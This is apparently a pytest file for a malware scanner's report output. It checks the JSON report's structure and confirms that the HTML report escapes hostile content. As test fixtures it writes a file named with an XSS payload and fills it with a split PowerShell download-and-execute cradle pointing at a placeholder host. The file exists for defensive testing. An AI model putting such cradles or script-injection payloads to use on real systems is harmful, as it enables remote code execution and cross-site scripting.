"""JSON and HTML reports: structure, escaping of hostile names/evidence, no scripts."""

from __future__ import annotations

import json
from pathlib import Path

from guardscan.report import html_report, json_report
from tests.conftest import scan
from tests.threats import J


def test_json_report_structure(threat_report) -> None:
    body = json.loads(json_report.render(threat_report))
    assert body["format_version"] == 1
    assert set(body["summary"]) == {"critical", "high", "medium", "low", "clean"}
    assert body["findings"] and {"path", "rule_id", "severity", "line", "offset", "evidence"} <= set(
        body["findings"][0]
    )
    assert len(body["files"]) == threat_report.files_scanned


def test_html_escapes_hostile_content(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "t"
    root.mkdir()
    hostile = root / "<script>alert(1)<!--.ps1"
    try:
        hostile.write_text(J(["IE", "X (New-Object Net.WebClient).Download", "String('http://h/</td><script>x')\n"]))
    except OSError:  # '<' and '>' are illegal in Windows filenames
        hostile = root / "x&quot;onload=alert(1).ps1"
        hostile.write_text(J(["IE", "X (New-Object Net.WebClient).Download", "String('http://h/</td><script>x')\n"]))
    html = html_report.render(scan(root, data_dir))
    assert "<script>" not in html and "<script" not in html.lower().replace("&lt;script", "")
    assert "&lt;/td&gt;&lt;script&gt;" in html
    assert "default-src 'none'" in html
